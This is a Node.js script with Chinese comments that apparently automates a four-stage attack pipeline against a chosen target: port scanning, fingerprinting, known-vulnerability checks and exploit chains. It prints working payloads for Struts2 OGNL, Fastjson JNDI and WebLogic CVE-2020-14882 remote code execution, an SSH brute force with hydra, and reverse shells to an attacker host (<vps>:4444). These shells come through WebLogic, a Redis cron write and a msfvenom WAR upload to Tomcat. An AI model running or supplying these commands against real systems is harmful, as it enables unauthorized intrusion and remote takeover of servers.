#!/usr/bin/env node
// 四阶段侦察验证流水线：端口 → 指纹 → 已知漏洞 → 利用链模板
// 用法：node scripts/recon-flow.mjs <目标> [--ports 1-1024] [--quick]
// 每一步都打印「命令 + 真实回显 + 判读」，不留黑盒。
import { spawnSync } from "node:child_process";
import { createRequire } from "node:module";

const require = createRequire(import.meta.url);
const target = process.argv[2];
if (!target) {
  console.log("用法: node scripts/recon-flow.mjs <目标/IP/CIDR/URL> [--ports 1-1024] [--quick]");
  process.exit(2);
}
const PORTS = (() => { const i = process.argv.indexOf("--ports"); return i > 0 ? process.argv[i + 1] : "1-1024"; })();
const QUICK = process.argv.includes("--quick");

const sh = (cmd, timeout = 240000) => {
  const t0 = Date.now();
  const r = spawnSync(cmd, { shell: true, encoding: "utf8", timeout, maxBuffer: 32 * 1024 * 1024 });
  return { cmd, out: (r.stdout || "") + (r.stderr || ""), code: r.status, ms: Date.now() - t0 };
};
const have = (bin) => {
  const r = spawnSync(process.platform === "win32" ? `where ${bin}` : `command -v ${bin}`, { shell: true, encoding: "utf8" });
  return r.status === 0 && (r.stdout || "").trim().length > 0;
};
const head = (s, n = 40) => s.split("\n").slice(0, n).join("\n");
const step = (n, title) => console.log(`\n═══ ${n}. ${title} ═══`);

const host = target.replace(/^https?:\/\//, "").split("/")[0].split(":")[0];

/* ── 1. 端口与服务 ── */
step(1, "端口服务识别");
if (have("nmap")) {
  const cmd = `nmap -Pn -sV --version-light -T4 -p ${PORTS} ${host}`;
  const r = sh(cmd, QUICK ? 90000 : 300000);
  console.log("$ " + cmd);
  console.log(head(r.out, 60));
  console.log("判读：OPEN 行给端口/服务/版本；版本号直接决定第 3 步查哪个 CVE。");
} else {
  console.log("本机无 nmap → 用内置 TCP connect 扫描");
  const sc = require("../lib/scanner.js");
  sc.tcpScan(host, [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 1433, 1521, 2049, 3306, 3389, 5432, 6379, 7001, 8000, 8080, 8443, 9000, 9200, 11211, 27017], { timeoutMs: 1500, concurrency: 128 })
    .then((ports) => {
      console.log("open:", JSON.stringify(ports));
      console.log("判读：有 80/443/8080 走 Web 指纹；6379/9200/11211 直接测未授权。");
    });
}

/* ── 2. 应用指纹 ── */
step(2, "应用指纹");
const urls = [`http://${host}`, `https://${host}`];
if (have("httpx")) {
  const cmd = `httpx -u ${urls.join(",")} -title -tech-detect -status-code -server -silent`;
  const r = sh(cmd, 120000);
  console.log("$ " + cmd);
  console.log(head(r.out, 30) || "(无回显)");
} else {
  console.log("本机无 httpx → 内置 httpProbe");
  const sc = require("../lib/scanner.js");
  for (const u of urls) {
    try {
      const p = await sc.httpProbe(u, { timeoutMs: 5000 });
      console.log(`$ GET ${u}  → status=${p?.status} title=${(p?.title || "").slice(0, 80)} tech=${JSON.stringify(p?.tech || [])}`);
    } catch (e) { console.log(`$ GET ${u}  → ERR ${e.message}`); }
  }
}
console.log("判读：[tech] 里出现 struts/fastjson/weblogic/shiro/spring 就直接进第 3 步对应项。");

/* ── 3. 已知漏洞验证 ── */
step(3, "已知漏洞验证");
if (have("nuclei")) {
  const cmd = `nuclei -u ${urls[0]} -severity low,medium,high,critical -silent -no-color -timeout 8 -retries 1`;
  console.log("$ " + cmd);
  const r = sh(cmd, QUICK ? 120000 : 420000);
  console.log(head(r.out, 40) || "(无命中)");
  console.log("判读：每行 [template-id] [proto] [severity] 命中即可复现；severity=critical 先打。");
} else {
  console.log("本机无 nuclei → 手工模板（按第 2 步指纹选一条）：");
  const manual = [
    ["struts2", "curl -s 'http://<host>/struts2-showcase/index.action' -d 'redirect:${\\%23a=(new java.lang.ProcessBuilder(\\'id\\')).start()}' -o /dev/null -w '%{http_code}'"],
    ["fastjson", "POST /api {\"@type\":\"java.lang.AutoCloseable\",\"@type\":\"com.sun.rowset.JdbcRowSetImpl\",\"dataSourceName\":\"ldap://<vps>:1389/exp\",\"autoCommit\":true}"],
    ["weblogic", "curl -s 'http://<host>:7001/console/css/%252e%252e%252fconsole.portal' -o /dev/null -w '%{http_code}'   # CVE-2020-14882"],
    ["shiro", "GET / 带 Cookie: rememberMe=<AES 序列化 payload>；回显 Set-Cookie rememberMe=deleteMe 即命中"],
    ["redis", "redis-cli -h <host> -p 6379 INFO   # 直接回 server 段即未授权"],
    ["ssh-weak", "hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://<host> -t 4 -f"],
  ];
  for (const [k, v] of manual) console.log(`  [${k}] ${v}`);
}

/* ── 4. 利用链复现 ── */
step(4, "利用链复现（按命中项选一条执行）");
const chains = {
  "weblogic CVE-2020-14882": [
    "curl -s 'http://<host>:7001/console/css/%252e%252e%252fconsole.portal?_nfpb=true&_pageLabel=&handle=com.tangosol.coherence.mvel2.sh.ShellSession(\"java.lang.Runtime.getRuntime().exec(\\'id\\');\")' ",
    "回显里出现 uid= 即 RCE 成立；随后换反弹：exec(\"bash -c 'bash -i >& /dev/tcp/<vps>/4444 0>&1'\")",
  ],
  "struts2 S2-045": [
    "curl -s 'http://<host>/index.action' -H \"Content-Type: %{#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse'].addHeader('X-Test','1')}.multipart/form-data\" ",
    "回显带 X-Test: 1 即 OGNL 执行；换成 ProcessBuilder 落 shell",
  ],
  "redis 未授权": [
    "redis-cli -h <host> CONFIG SET dir /var/spool/cron/",
    "redis-cli -h <host> CONFIG SET dbfilename root",
    "redis-cli -h <host> SET x '\\n\\n*/1 * * * * bash -i >& /dev/tcp/<vps>/4444 0>&1\\n\\n'",
    "redis-cli -h <host> SAVE   → 等一分钟回连",
  ],
  "tomcat 弱口令": [
    "msfconsole -q -x 'use auxiliary/scanner/http/tomcat_mgr_login; set RHOSTS <host>; set RPORT 8080; set USERPASS_FILE /usr/share/metasploit-framework/data/wordlists/tomcat_mgr_default_userpass.txt; run'",
    "登录成功后 msfvenom 打 war 上传：msfvenom -p java/jsp_shell_reverse_tcp LHOST=<vps> LPORT=4444 -f war -o s.war",
  ],
};
for (const [k, v] of Object.entries(chains)) {
  console.log(`\n[${k}]`);
  for (const line of v) console.log("  " + line);
}
console.log("\n判读口径：命令回显里出现 id/uid、X-Test、deleteMe、redis version → 该链成立；全部无回显则换端口档位与 UA 再跑一轮。");
